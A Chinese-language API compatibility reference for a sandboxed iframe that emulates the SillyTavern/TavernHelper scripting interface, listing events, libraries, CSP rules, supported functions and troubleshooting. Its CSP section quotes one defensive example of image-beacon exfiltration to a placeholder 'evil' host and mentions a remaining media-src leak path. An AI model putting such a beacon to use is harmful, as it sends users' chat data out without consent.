**其余常量**（`tavern_events` 共 82 个名字，`iframe_events` 共 9 个）：

- **名字全部存在**（`CHAT_CREATED` 等未桥接项也是字符串，`eventOn` 不会因 `undefined` 炸）；2026-10-23 起按 JSR 4.11.3 的完整词汇表安装。
- **但只有上表列出的会被触发**。这是刻意的：宿主没有该信号的观测面，凭空发事件等于给你的
  前端假数据，会让「等事件再渲染」的逻辑永久卡住；`CHAT_CREATED` / `CHAT_DELETED` /
  `CHARACTER_*` 仍未桥接（iframe 快照只绑定当前聊天/当前角色，无法区分重命名与删除+新建），
  需要时请看侧栏/面板或轮询。

> 实践建议：**要刷新就轮询自己的数据**（`getVariables` / `getChatMessages` + `setInterval`，
> 或者像内置状态栏那样在 `eventOn(MESSAGE_RECEIVED)` 之外再加一个 1-2s 的低频 `setInterval`）。
> 不要设计成"只靠 GENERATION_ENDED 触发一次"的架构——它不会来。

### 3.3 可用的库

iframe 头里会注入（走 CSP 白名单的 jsdelivr）：

| 全局 | 版本 | 状态 |
|---|---|---|
| `_`（lodash） | 4.17.21 | ✅ |
| `$` / `jQuery` | 3.7.1 | ✅ |
| `showdown` | 2.1.0 | ✅（`builtin.renderMarkdown` 依赖它） |
| `Vue` | 3.5.40（runtime global prod） | ✅（JSR 消息 iframe 同款；Vue SFC bundle 的 `module.exports = Vue` 直接可用） |
| `VueRouter` | 4.6.4（global prod） | ✅ |
| `z`（Zod） | 4.4.3（模块命名空间） | ✅（同时支持 `z.object` 与 `mvu_zod.js` 的 `z.z`） |
| `YAML` | yamljs 0.3.0 | ✅ `parse` / `stringify`；`parseDocument(...).toJS()` 由 shim 补齐。不是 eemeli/yaml 的完整 Document API |
| `toastr` | — | ✅ 最小实现（`info/success/warning/error/clear`，渲染 iframe 内浮层，不引入外部库） |
| `PIXI` / `hljs` / `Popper` / Font Awesome | — | ❌ 用 CDN 自己按需引入（白名单 CDN 可用） |

```html
<!-- 这些 CDN 在白名单里，可以直接用 -->
<script type="module" src="https://esm.sh/vue@3"></script>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
```

> Vue 3.5.40 / vue-router 4.6.4 / Zod 4.4.3 固定版本；Vue 与 Vue Router 用
> `cdn.jsdelivr.net`，Zod 通过 `+esm` 模块设置 `window.z`。三者都在 CSP 的
> `script-src` 白名单内，不需要打开「允许外部资源」。
> CSP `img-src` / `font-src` 放行 `data:`、`blob:` 与**同一个 CDN 白名单**——
> 卡把字体解密到 blob URL 后再 `@font-face`、把图片以 data/blob 内联都是常见做法。
> 白名单外的图床/字体 CDN 会被拦截：`img-src` 的裸 `https:` 曾被卡脚本当作外发通道
> （`new Image().src = 'https://evil/?' + 数据`），因此改为显式域名白名单。
> 需要跨域图床时开启「允许美化前端加载外部资源」。
> `media-src` 仍放行 `https:`：音频播放（`playAudio` 的 CDN 音源）依赖它，这是已知的
> 残留外发通道。

> 白名单外的 CDN / HTTPS API：在设置页开启「允许美化前端加载外部资源」后，
> `script-src` / `style-src` / `connect-src` 会额外放行 `https:`（`connect-src` 同时保留 `blob:`，卡生成的 blob URL 可被 `fetch` 读取）。开启后外部脚本
> 可以把 iframe 里可见的聊天数据发出去，只对信任的卡开启。

---

## 4. 可用清单：其它读取面

| 函数 | 状态 | 说明 |
|---|:--:|---|
| `SillyTavern.getContext()` | ⚠️ | 返回只读面：`chatId` / `chat` / `chat_metadata` / `chatMetadata` / `name1`（你）/ `name2`（角色）/ `characterId`（当前索引）/ `characters`（当前角色卡）/ `characterNames` / `eventSource` / `eventTypes` / `extensionSettings` / `chatCompletionSettings` / `getCharacterCardFields()`（当前卡真实字段）。`extensionSettings` / `chatCompletionSettings` 由沙箱 localStorage 持久（页面重载仍在），`saveChat` / `saveSettingsDebounced` 为 Promise/空操作——变量与楼层已由 helper RPC 落盘，不会写宿主设置 |
| `SillyTavern.SlashCommandParser` / `SillyTavern.SlashCommand` | ✅ | iframe 本地命令注册面：`fromProps({name, callback, helpString})` + `addCommandObject(command)` + `commands`；`triggerSlash` 优先命中本地命令并在 iframe 内执行回调，带 `\|` 的管道仍交给宿主解释器（见 §6） |
| `SillyTavern.loadWorldInfo(name)` | ✅ | 读当前聊天的世界书并返回 ST 形状 `{ entries: { [uid]: entry } }`；优先会话副本，其次基础资产/卡内嵌书。只读，写回仍走 `updateWorldbookWith` 的会话副本 |
| `getCurrentMessageId()` | ✅ | 当前 iframe 所属楼层；侧栏/MVU 模板为 `-1`（最新）。没有楼层绑定时也不要拿它做范围上界，优先 `getLastMessageId()` |
| `getLorebook(name)` / `getWorldbook(name)` | ✅ | 返回条目数组，含 `world` 字段、ST 原字段和 JSR 别名（`name` / `enabled` / `strategy.keys`）。名字缺省取角色卡绑定的世界书，其次全局激活的第一本，最后卡内嵌书名。**优先读当前聊天的会话副本**，没有副本才读基础 `worlds/` 资产；写回时 JSR 别名转回 ST 字段，且只写会话副本 |
| `getLorebooks()` / `getWorldbookNames()` / `getLorebookNames()` | ✅ | 当前聊天可见的全部世界书名（基础资产 + 会话新建 - 会话删除） |
| `getGlobalWorldbookNames()` | ✅ | 当前全局激活的世界书名 |
| `getCharWorldbookNames()` / `getCharLorebooks()` | ✅ | **同步**返回 `{ primary, additional: [] }`；名字取卡内 `extensions.world`，其次内嵌书 `characterBook.name`，都没有为 `null` |
| `getCurrentCharPrimaryLorebook()` | ✅ | 同步返回主链接书名（或内嵌书名），没有为 `null` |
| `getChatWorldbookName()` / `getChatLorebook()` | ✅ | 同步返回 `chat_metadata.world`（当前聊天的会话绑定），没有为 `null` |
| `getChatWorldbookNames()` | ⚠️ | 只返回当前聊天的会话绑定（没有为 `[]`），不是全局激活列表 |
| `setChatLorebook(name)` | ✅ | 写 `chat_metadata.world`（会话级，随聊天文件走） |
| `getOrCreateChatLorebook()` / `getOrCreateChatWorldbook()` | ✅ | 没有会话绑定就创建一本会话世界书并绑定 |
| `updateWorldbookWith(name, updater)` | ✅ | 先 `getWorldbook`，在 iframe 内执行 `updater(entries)`，再把结果写入**会话副本**（`lorebook.put`）。updater 可返回 ST 或 JSR 形状；JSR 别名在落库前转回 ST 字段。基础世界书资产与卡内嵌书永不被写 |
| `replaceWorldbook` / `createOrReplaceWorldbook` | ✅ | 写当前聊天的会话副本（整表） |
| `createWorldbook` / `createLorebook` | ⚠️ | **会话级新建**：写进本聊天的覆盖层；同名基础资产存在时抛错（基础资产不归前端写） |
| `deleteWorldbook` / `deleteLorebook` | ⚠️ | 会话级删除：只存在于会话的书直接移除；基础资产用空墓碑覆盖本聊天，`worlds/<name>.json` 不动 |
| `getLorebookEntries` / `replaceLorebookEntries` / `setLorebookEntries` / `updateLorebookEntriesWith` / `createLorebookEntries` / `createLorebookEntry` / `deleteLorebookEntries` / `deleteLorebookEntry` / `createWorldbookEntries` / `deleteWorldbookEntries` | ✅ | 全部走会话世界书副本；uid 自动补齐，返回 JSR 形状 |
| `getLorebookSettings()` / `setLorebookSettings()` | ⚠️ | iframe 内镜像；生成仍用宿主世界书设置，`set` 会 console.warn |
| `getScriptTrees(option)` | ✅ | 按 `type` 读 `character` / `preset` / `global`；character 默认会话副本，preset 回落到激活预设内嵌树，global 读会话覆盖层 |
| `replaceScriptTrees(trees, option)` / `updateScriptTreesWith(fn, option)` | ✅ | 三种来源都写当前聊天的会话覆盖层；`updateScriptTreesWith` 仍先落盘再发布 `mg-zod-ready`（GM 面板依赖 resolve=已保存） |
| `getScriptInfo()` / `replaceScriptInfo()` / `getScriptName()` | ✅ | 脚本容器 iframe 读自己的节点；`replaceScriptInfo` 回写会话脚本树 |
| `getScriptButtons()` / `replaceScriptButtons()` / `updateScriptButtonsWith()` / `appendInexistentScriptButtons()` | ✅ | 容器 iframe 的按钮列表；右栏「卡脚本」渲染按钮条，点击回投事件；列表同时回写节点 `button` |
| `getAllEnabledScriptButtons()` | ✅ | 聚合三种来源里启用脚本的可见按钮（`{ [scriptId]: [{ button_id, button_name }] }`） |
| `getButtonEvent(name)` / `eventOnButton(name, fn)` | ✅ | 事件 id 为 `<scriptId>_<hash>`；容器按钮条按同一 id 派发 |
| `getIframeName()` / `getMessageId(name)` / `reloadIframe()` | ✅ | 消息 iframe 为 `TH-message-<id>`，脚本容器为 `TH-script-<id>`；未知名字抛错 |
| `TavernHelper.iframe.self()` / `list()` / `broadcast(type, ...args)` / `emitTo(token, type, ...args)` | ✅ | 跨 iframe 显式通道：`self` 返回本 iframe 的 token，`list` 返回当前挂载的全部 token，广播不回声给发送者；`eventEmit` 仍是 iframe 本地语义 |
| `generate(config)` / `generateRaw(config)` | ⚠️ | 见 §2.4：宿主代理卡内 OpenAI 兼容 API，非流式返回文本；仍需 `custom_api` |
| `getModelList({apiurl, key})` | ✅ | 见 §2.4：返回模型 id 数组；Key 不回传 |
| `stopGenerationById` / `stopAllGeneration` | ⚠️ | 返回 `false`（非流式无可取消句柄） |
| `getCharData(name?)` | ✅ | JSR 形状 `v1CharData`（顶层 + `.data`），带真实头像 URL；非当前角色返回 `null`（同步面只装载当前卡） |
| `getCharacter(name)` | ⚠️ | 异步读角色卡原始数据（`character.get`）。身份由 helper 绑定决定，**只能读当前会话的角色**：别的名字返回 403（不泄露他人卡内容），未知名字返回 `null` |
| `getCharacterNames()` / `getCharacterIds()` / `getCurrentCharacterName()` / `getCurrentCharacterId()` | ✅ | 快照同步面 |
| `getCharAvatarPath(name?)` | ⚠️ | 只对当前角色返回头像 URL，其它名字 `null` |
| `getChatHistoryBrief()` / `getChatHistoryDetail()` | ✅ | 从快照消息派生（`mes`/`is_user`/`extra`） |
| `RawCharacter` | ⚠️ | 只读类：`find`/`findIndex`/`getCardData`/`getAvatarId`/`getRegexScripts`/`getWorldbookNames`；写方法不存在 |
| `getPreset(name?)` / `getPresetNames()` / `getLoadedPresetName()` / `getProxyPresetNames()` | ✅ | **真实预设**从快照读取（`in_use` 等于激活预设）；未知名字返回 `null` |
| `replacePreset` / `updatePresetWith` / `createPreset` / `createOrReplacePreset` | ✅ | 会话级预设副本（不写 `presets/*.json`） |
| `deletePreset` / `renamePreset` / `loadPreset` / `setPreset` | ❌ | 显式抛错：预设删除/改名/激活是面板资产操作 |
| `getPersonaNames()` / `getPersonaIds()` / `getCurrentPersonaName()` / `getCurrentPersonaId()` / `getPersona()` | ✅ | 快照同步面；`getPersona` 返回会话副本优先的完整对象 |
| `getPersonaAvatarPath()` | ⚠️ | 快照里只有头像串时返回它，否则 `null` |
| `replacePersona` / `updatePersonaWith` / `createPersona` / `createOrReplacePersona` | ✅ | 会话级人设副本 |
| `deletePersona` | ❌ | 显式抛错：人设删除是面板资产操作 |
| `getTavernRegexes(option)` | ✅ | **同步**返回 ST `TavernRegex` 形状，按 `type`（global/character/preset）过滤；`in_use` 返回三来源合并后的生效集；基础集合与当前聊天的会话覆盖按 `scriptName` 合并（会话优先） |
| `formatAsTavernRegexedString(text, source, destination, option?)` | ✅ | 同步返回 `string`；`source` 为 `user_input`/`ai_output`/`slash_command`/`world_info`/`reasoning`，`destination` 为 `display`/`prompt`；未显式给 `scripts` 时应用会话覆盖后的集合，`option.scope` / `option.type`（含 `in_use`）选择来源；旧的 `(text, placement, option)` 姿势仍兼容 |
| `isCharacterTavernRegexesEnabled()` | ✅ | 恒 `true`（卡级正则跟随角色卡启用） |
| `replaceTavernRegexes(regexes, {type})` / `updateTavernRegexesWith(updater, {type})` | ✅ | **会话级覆盖**：只写本聊天的 `regexScripts[type]`，不写全局/角色卡/预设基础资产；`updateTavernRegexesWith` 返回更新后的 ST `TavernRegex[]`（Promise）；清除覆盖用宿主 `regex.reset-session`，脚本侧没有公开的 reset 名 |
| `substitudeMacros(text)` | ✅ | 本地同步宏展开（角色/用户/描述/人设/楼层/变量/random/roll/时间 + `registerMacroLike`）；未知宏原样保留 |
| `registerMacroLike(name, fn)` / `unregisterMacroLike(name)` | ✅ | 只影响本 iframe 的宏展开 |
| `initializeGlobal(name, value)` / `waitGlobalInitialized(name)` | ✅ | 本地全局注册 + 15s 轮询等待 |
| `injectPrompts(prompts)` / `uninjectPrompts(ids)` | ⚠️ | iframe 本地注入列表，只进入 `TavernHelper.generate` 的请求；不进入宿主 AgentLoop 生成 |
| `getTavernHelperVersion()` | ✅ | `'4.11.3'`（本轮实现的 API 代际） |
| `getTavernVersion()` | ⚠️ | `'0.0.0'`：semver 形状，避免 `compare-versions` 抛错，同时让 ST 特性门保持关闭 |
| `getScriptId()` | ⚠️ | 脚本容器 iframe 返回节点 id；消息 iframe 返回 `'dsh-soulmojito-frontend'` |
| `EjsTemplate.evalTemplate(code, context)` | ✅ | 宿主 `template.render`（同一 `node:vm` 沙箱）；`prepareContext` 提供变量/世界书/角色/预设读取 |
| `EjsTemplate.getFeatures()` | ⚠️ | 返回 `enabled: true` + 生成/渲染 loader 全关（本插件不跑 EJS 注入管线） |
| `isAdmin()` / `getExtensionType()` / `isInstalledExtension()` / `getExtensionStatus()` / `getTavernHelperExtensionId()` | ⚠️ | 只认 JSR 扩展自身（`'JS-Slash-Runner'`）；不枚举 ST 扩展目录 |
| `installExtension` / `uninstallExtension` / `reinstallExtension` / `updateExtension` | ❌ | 显式抛错：扩展管理不属于沙箱前端 |
| `formatAsDisplayedMessage(text, option)` | ✅ | 宏 → display 正则 → showdown，同步返回 HTML |
| `retrieveDisplayedMessage` / `refreshOneMessage` | ❌ | 宿主消息 DOM 在沙箱外，显式抛错 |
| `errorCatched(fn)` | ✅ | 同步/Promise 错误弹 error toast 后继续抛出 |
| `playAudio(type, {url, title?})` / `pauseAudio(type)` / `audioEnable` / `audioImport` / `audioMode` / `audioPlay` / `audioSelect` | ✅ | iframe 内 `<audio>`，`bgm` / `ambient` 两通道 |
| `getAudioList` / `replaceAudioList` / `appendAudioList` / `getAudioSettings` / `setAudioSettings` / `getCurrentAudio` | ⚠️ | 语义对齐 JSR 的可观察字段；状态在沙箱 localStorage **按角色持久**（见 §2.5，上限 512KB/角色），刷新/重开聊天后仍在；不跨 iframe 实时同步，重载后不自动续播 |
| `localStorage` | ✅ | 按角色持久，见 §2.5（上限 512KB/角色）；`sessionStorage` 仍为 iframe 内存 |
| `indexedDB` | ✅ | 虚拟 IndexedDB，见 §2.5：单 store 的 open/create/transaction/get/put/delete/clear/getAll/getAllKeys/deleteDatabase、createIndex、index 查询与 cursor、`IDBKeyRange`；二进制与普通对象两种记录都支持；`unique`/`multiEntry`/`index.delete`/`cursor.update` 与多 store 原子事务仍不支持 |
| `getCharNames()` / `getCharacterNames()` | ✅ | 角色名列表 |
| `builtin.renderMarkdown` / `copyText` / `parseRegexFromString` / `uuidv4` / `saveSettings` / `addOneMessage` | ✅ | 宿主无关的子集；`addOneMessage` 映射到 `createChatMessages`（会真实落盘） |
| `builtin.reloadEditor` / `renderPromptManager` / `promptManager` / `getImageTokenCost` / `getVideoTokenCost` | ❌ | 触及宿主 DOM/生成管线，显式抛错 |

### 4.1 正则写面：会话覆盖（2026-10-24）

`replaceTavernRegexes(regexes, { type })` / `updateTavernRegexesWith(updater, { type })`
只接受 `type: 'global' | 'character' | 'preset'`，把结果写进当前聊天的
`chats/<角色>/<聊天>.jsonl.scripts.json` 的 `regexScripts[type]`。基础正则资产
（`state.regexScripts`、角色卡 `extensions.regex_scripts`、预设内嵌脚本）保持只读。

合并规则：

- 会话覆盖与基础集合按 `scriptName` 合并，**同名会话脚本替换基础脚本**；会话新增的名字追加。
- 某次 `replace` 传入的列表会替换该 `type` 的会话覆盖表；但基础资产里没有出现在覆盖表中的**其他名字仍然生效**（覆盖层不是删除面）。要移除一条基础脚本，请写同名 `enabled:false` 条目把它停用，或用宿主 `regex.reset-session` 丢弃整个覆盖回到基础集合。
- `type:'preset'` 是聊天内预设来源的覆盖副本，切换激活预设后仍属于这条聊天的覆盖层，直到 reset。

读面：`getTavernRegexes` / `formatAsTavernRegexedString`（本地同步面）、
宿主 `regex.get` / `regex.format`、`snapshot.regexScripts + snapshot.sessionRegexScripts`、
ST 的 `generate` / `preview` / `/regex`、`display` 与 `frontend/latest`、
`chat/<id>` 的 `displays`，以及 AgentTavern 投影器与历史导入都读合并后的集合。
面板的正则列表/编辑器仍只编辑基础资产，不显示某个聊天的覆盖层。

**边界**：没有 `chatId` 的读取面（未绑定聊天的 iframe、面板正则编辑器、
`buildSnapshot` 的无聊天分支）只能看到基础集合；会话覆盖属于某条聊天，不会
被这些入口伪造或泄漏。

---

## 5. 明确不可用（❌）——调用会报错或函数不存在

### 5.1 生成控制

| 函数 | 结果 |
|---|---|
| `generate()` / `generateRaw()` | ✅ / ⚠️ 见 §2.4：卡内 OpenAI 兼容源由宿主代理，支持流式增量，最终 Promise 返回完整文本 |
| `stopGenerationById()` / `stopAllGeneration()` | ✅ 通过宿主 AbortController 中止，返回 `Promise<boolean>` |
| `triggerSlash('/trigger')` | ✅（受控）**两种姿势**：① 同一次调用里 `/send 文本\|/trigger`（卡最常见的开局/行动写法）；② 本 iframe 先用 `createChatMessages` 建用户楼层，再单独 `/trigger`。桥接层把这次写入的**用户楼层**替换成一次宿主 composer 发送，随后由 AgentLoop 生成；两条都不成立时抛 `trigger is not available in this context` |
| `triggerSlash('/regenerate')` / `'/stop'` | ⚠️ `/regenerate` 仅在 **ST 架构 + 宿主会话空闲**时可用（走宿主 `generateFor`）；AgentTavern 或生成中会显式报错。`/stop` 同时中止 ST 主生成与卡内 `generate` 桥，返回空输出 |

生成由宿主 AgentLoop 驱动。卡前端只能通过上述受控路径把**自己刚写入的那一条用户楼层**交给宿主；不能让前端任意改写已有历史或重复结算，这是架构边界，不是"还没做"。

### 5.2 世界书 / 角色卡写入

| 函数 | 结果 |
|---|---|
| `createWorldbook` / `createOrReplaceWorldbook` / `deleteWorldbook` / `replaceWorldbook` | ⚠️ 会话级：新建/整表写进本聊天副本；删除基础资产时写空墓碑，`worlds/<name>.json` 不动 |
| `updateWorldbookWith` | ✅ 只写当前聊天的**会话副本**（见 §4）；基础 `worlds/<name>.json` 与卡内嵌书不受影响 |
| `createWorldbookEntries` / `deleteWorldbookEntries` / 条目 CRUD | ✅ 全部落在会话世界书副本 |
| `rebindGlobalWorldbooks` / `rebindCharWorldbooks` / `rebindChatWorldbook` / `setCurrentCharLorebooks` | ❌ 显式抛错：绑定属于面板资产；聊天内绑定用 `setChatLorebook` |
| `createCharacter` / `createOrReplaceCharacter` / `deleteCharacter` / `replaceCharacter` / `updateCharacterWith` | ❌ 显式抛错：角色卡文件归面板/Agent 工具 |
| 人设（persona）家族 | ⚠️ 读取 ✅；`replacePersona`/`updatePersonaWith`/`createPersona`/`createOrReplacePersona` 写会话副本；`deletePersona` 显式抛错 |
| 预设（preset）家族 | ⚠️ 读取 ✅（真实预设）；`replacePreset`/`updatePresetWith`/`createPreset`/`createOrReplacePreset` 写会话副本；删除/改名/激活显式抛错 |

写**基础资产**走管理面板或 Agent 工具（`card_put` / `world_put` 等，带确认协议）。
前端只被允许改「本聊天的会话世界书副本」：误触最坏只污染这一条聊天，删掉副本
（或点「重置会话世界书」）即可回到卡原版。

### 5.3 脚本 / 扩展 / 音频 / 其它

| 家族 | 结果 |
|---|---|
| 脚本容器 | ✅ 右栏「卡脚本」tab：每个脚本独立沙箱 iframe；`getScriptId/Name/Info`、`replaceScriptInfo`、`getScriptTrees(type)`、`replaceScriptTrees`、`getAllEnabledScriptButtons` 可用；按钮条渲染在容器内并回投事件 |
| 扩展安装/卸载/更新 | ❌ 显式抛错；`isAdmin`/`getExtensionType`/`isInstalledExtension`/`getExtensionStatus`/`getTavernHelperExtensionId` 只认 JSR 扩展自身 |
| `playAudio` / `pauseAudio` / `getAudioList` / `replaceAudioList` / `appendAudioList` / `getAudioSettings` / `setAudioSettings` / `getCurrentAudio` / `audioEnable` / `audioImport` / `audioMode` / `audioPlay` / `audioSelect` | ✅ iframe 内 `<audio>`，只影响本前端，不写宿主播放器 |
| `formatAsDisplayedMessage` | ✅ 宏 → display 正则 → showdown |
| `retrieveDisplayedMessage` / `refreshOneMessage` | ❌ 宿主消息 DOM 在沙箱外，显式抛错 |
| `errorCatched` / `getMessageId` | ✅ 均已提供 |
| `registerVariableSchema` | ⚠️ 保存 schema 供 iframe 内变量管理器读取，不参与服务端校验 |
| `injectPrompts` / `uninjectPrompts` | ⚠️ 只影响本 iframe 的 `TavernHelper.generate`，不进入宿主 AgentLoop |
| `TavernHelper.iframe` 家族（跨 iframe 通信） | ✅ `self` / `list` / `broadcast` / `emitTo`；token 注册表由宿主维护，发送者不自收 |

### 5.4 正则资产写入

| 家族 | 结果 |
|---|---|
| `replaceTavernRegexes` / `updateTavernRegexesWith` | ✅ 会话级覆盖（见 §4.1），不是不可用 |
| 写入基础全局 / 角色卡 / 预设正则文件 | ❌ 面板 / Agent 资产；前端只能写本聊天的覆盖层 |
| `importRawTavernRegex` | ❌ 显式抛错：原始正则资产导入仍归面板 |

**调用不存在或明确不支持的函数会抛带原因的 error**——这是特性：
它让"照抄的代码"在第一时间显式失败，而不是悄悄什么都不做。

---

## 6. STscript（`triggerSlash`）

`window.triggerSlash(command)` / `triggerSlashWithResult(command)` 已暴露，返回 `Promise<string>`；
内部走同一个 `slash` op。

```js
await triggerSlash('/setvar mood calm')
```

**iframe 本地命令注册（2026-10-24）**：部分卡与面板脚本会用 ST 的注册面注册自己的
命令（`SillyTavern.SlashCommand.fromProps` + `SillyTavern.SlashCommandParser.addCommandObject`）。
这两个对象由 `tavern-jsr` 提供，命令表是 iframe 本地的；`triggerSlash('/<name>')`
命中本地命令时**直接在该 iframe 执行回调**，不再转给宿主解释器（宿主不认识它们，
会按未知命令报错）。带 `|` 的管道仍交给宿主解释器，保证受控的 `/send …|/trigger` 语义不变。

```js
SillyTavern.SlashCommandParser.addCommandObject(
  SillyTavern.SlashCommand.fromProps({ name: 'openpanel', callback: () => { openPanel(); return ''; } }),
);
await triggerSlash('/openpanel'); // 本地执行，不产生 helper 请求
```

生成控制里 `/trigger` 把本次写入的用户楼层交给宿主 composer，由 AgentLoop 生成一次；
`/regenerate` 在 ST 架构走宿主 `generateFor`（AgentTavern 或生成中显式报错）；
`/stop` 同时中止 ST 主生成与卡内 `generate` 桥。

服务端可用命令（`POST /helper` 的 `slash` op）：

| 类别 | 命令 | 状态 |
|---|---|---|
| 变量 | `/setvar` `/getvar` `/addvar` `/incvar` `/decvar` `/delvar` `/setglobalvar` `/getglobalvar` `/delglobalvar` `/hasvar` `/hasglobalvar` | ✅ |
| 分支/随机 | `/if` `/random` `/roll` `/pick` | ✅ |
| 聊天 | `/send` `/sys` `/cut` | ✅ |
| 正则 | `/regex name=x` | ✅ |
| 生成 | `/trigger`（含 `/send 文本\|/trigger` 管道） | ✅ 受控：本次写入的用户楼层交给宿主 composer（见 §5.1） |
| 生成 | `/regenerate` `/stop` | ⚠️ `/regenerate` 仅 ST 架构可用；`/stop` 两架构都可用（中止在途生成） |
| iframe 本地注册命令（`SlashCommandParser.addCommandObject`） | ✅ 在 iframe 内执行回调，不经宿主 |
| 其它 ST 命令（`/echo` 之外的显示类、`/impersonate`…） | ❌ 解析失败 |

`/echo` 被接受但丢弃输出（没有宿主输入框可放）。`/sys` 插入一条系统楼层
（`role: 'system'`、`name: 'System'`、`extra.type = 'system'`），与酒馆的
`sendSystemMessage` 同形；按本仓库既有 `is_system` 约定，它只作为聊天内系统提示
展示并可被 `getChatMessages` 读回，不会进入模型上下文。

命令正文可以跨行：只有下一行以 `/` 开头时才开启新命令（行首 `//` 是注释）。
卡常把角色卡摘要逐行塞进 `/sys`，这些换行属于参数正文，不会被拆成命令。

---

## 7. 常见写法对照（抄 JSR 代码时的救急表）

| JSR 里的写法 | 这里怎么写 |
|---|---|
| `window.parent.SillyTavern.getContext()` | `SillyTavern.getContext()` |
| `await triggerSlash('/setvar x 1')` | `await replaceVariables({...getVariables(), x: 1})` |
| `eventOn(tavern_events.GENERATION_ENDED, refresh)` | `setInterval(refresh, 1500)` + `eventOn(tavern_events.MESSAGE_RECEIVED, refresh)`；`TavernHelper.generate` 成功时另有 `iframe_events.GENERATION_ENDED` |
| `toastr.error('…')` | 直接用：`toastr` 已内置最小实现 |
| `$('#chat').append(...)`（改宿主 DOM） | 只能改自己 iframe 内的 DOM |
| `fetch('/api/backends/…')` | 🧱 不可用；需要的数据请走本页的 `get*` 函数 |
| `Vue.createApp(...)` | 直接用：`Vue` / `VueRouter` 已注入 |
| `generate({user_input, custom_api, …})` | 直接用：插件服务器代理卡内 OpenAI 兼容 API（见 §2.4），不要自己 `fetch` |
| `getVariables({type: 'preset'})` | 用 global 或 chat 作用域替代 |
| `setChatMessages([...], {refresh: 'all'})` | `refresh` 无效；自己重绘当前 UI |
| `createWorldbookEntries(...)` | 提示用户去面板操作，或让 Agent 调 `world_*` 工具 |
| `updateWorldbookWith(name, fn)` | 直接用：写当前聊天的会话副本；要回退就点右栏「卡脚本」→「重置会话世界书」 |
| `window.top.document` 上的悬浮面板 | `window.top` 已指向宿主 facade，`document` 代理真实 iframe document；挂载点写 `document.body` 即可 |

---

## 8. 排错：症状 → 原因

| 症状 | 原因 | 处理 |
|---|---|---|
| `this frontend is not bound to a Tavern chat` | 当前消息不属于任何酒馆会话（或绑定尚未建立） | 在酒馆聊天里打开；等绑定完成再调用 |
| `unsupported variable scope 'preset'` | 用了 §1.1 表里不支持的作用域 | 改用 global/chat/message |
| `message_id 12 is out of range (chat has 8 messages)` | 楼层号越界 | 用 `getLastMessageId()` 或负数深度 |
| `chat 'xxx' not found` | 聊天被删除 / 绑定指向旧文件 | 刷新页面；或重新打开该聊天 |
| 事件监听写了但永远不触发 | 监听的是 §3.2 之外的"不触发"事件 | 改为轮询，见 §3.2 建议 |
| `xxx is not a function` | 调用了 §5 的不可用函数 | 查表替换 |
| `Failed to fetch` / 请求被拦 | 用了 `fetch`/XHR/WebSocket | 🧱 结构性限制，改用兼容函数 |
| 控制台反复出现 `Tracking Prevention blocked access to storage for <URL>`（cdnjs / 字体 CSS） | Edge/Chrome 的跟踪防护阻止第三方 CDN 使用 Cookie/localStorage；样式与脚本本身仍会加载 | 不是插件 CSP，也不是卡错误；介意日志可在浏览器允许该 CDN，或忽略 |
| `Connecting to 'http://127.0.0.1:3080/version' violates ... connect-src https: blob:` | 卡的前端把 `/version` 探测发到宿主机 HTTP 端点；沙箱 CSP 默认/外部资源模式都只放行 `https:`，不开放宿主 HTTP | 这是刻意的隔离边界；该探测在 MagVarUpdate 内被 catch 后回落版本号，不影响 MVU。不要为它放开 `connect-src http:` |
| 卡报 `SillyTavern.loadWorldInfo is not a function` | MagVarUpdate 的角色设置覆盖会读 `SillyTavern.loadWorldInfo` | 更新构建：返回 `{ entries: { [uid]: entry } }`，只读当前聊天世界书（会话副本优先） |
| 改了 `data` 但界面没变 | `setChatMessages` 的 `refresh` 无效 | 自己重绘 |
| `renderMarkdown` 输出原文 | showdown 脚本未加载（CDN 被墙/离线） | 自行降级或内联渲染 |
| `Mvu.getMvuData()` 返回 `undefined` | 聊天还没有 `stat_data`（新卡首轮尚未投影）或当前卡未被识别为 MVU 卡 | 先发一轮让投影器结算；确认卡内有 `<UpdateVariable>` / `MagVarUpdate` / `StatusPlaceHolderImpl` |
| 启动时报 `lodash.min.js: Expected a function`，调用栈指向 `util.ts` | 卡脚本在模块求值阶段执行 `_.debounce(SillyTavern.saveChat, …)`，旧 shim 上没有 `SillyTavern.saveChat` | 更新构建：`SillyTavern.saveChat` 返回已解决的 Promise（变量/楼层写盘仍走 helper RPC），`saveSettingsDebounced`、`extensionSettings`、`chatCompletionSettings` 同步补齐 |
| 启动时报 `external var "YAML":1 Uncaught ReferenceError: YAML is not defined` | MagVarUpdate 在模块求值时读取全局 `YAML` 的 `parse` / `stringify` / `parseDocument` | 更新构建：iframe 预注入 yamljs（经典脚本，`window.YAML`），并补 `parseDocument(...).toJS()`；CDN 失败时用 JSON 兜底避免直接 ReferenceError |
| 卡报 `getAllVariables is not defined`，或 `Mvu.getAllVariables is not a function` | 卡用合并变量表读当前 MVU 树 | 更新构建：`window.getAllVariables()` 与 `Mvu.getAllVariables()` 返回 `global ← character ← chat ← 最新楼层` 的合并表，`stat_data` 在顶层 |
| 控制台反复 500 且卡报 `character variables are read-only` | 卡把 `{type:'character'}` 当可写表（UI 偏好、镜像快照） | 更新构建：角色作用域写入 `state.json` 的 `characterVariables[角色名]` 覆盖层，角色卡文件保持只读；删除该键即重置 |
| 首次挂载报 `棋盘宿主通信初始化失败：页面安全策略阻止了本地消息桥` | 卡通过 `window.top.Function` 在“宿主 realm”构造 `postMessage` 函数，旧 facade 没有转发 `Function` | 更新构建：`window.top` / `window.parent` facade 暴露 `Function` 与浏览器全局兜底；函数仍在沙箱 iframe 内执行 |
| 卡点击发送后提示 `/trigger is not available` 并回退到 DOM 派发 | 卡用 `createChatMessages` 建用户楼层后要求前端触发宿主生成，或直接用 `/send …|/trigger` 一条管道发送 | 更新构建：本次调用写入的用户楼层会被替换成一次宿主 composer 发送（两种姿势都支持）；没有可归属楼层时仍明确报错，避免双驱动或重复楼层 |
| 控制台出现 `POST …/helper 500`，紧接着 `Uncaught (in promise) Error: /trigger is not available in this context` | 卡把 `/send 文本\|/trigger` 当一条 STscript 发送；旧构建让 `/send` 落盘后由 `/trigger` 抛错，于是用户楼层留下了、生成却没启动（刷新会再叠一条） | 更新构建：`/trigger` 在管道里作为宿主生成请求返回（HTTP 200），由桥接层接手；不再产生 500 与未捕获异常 |
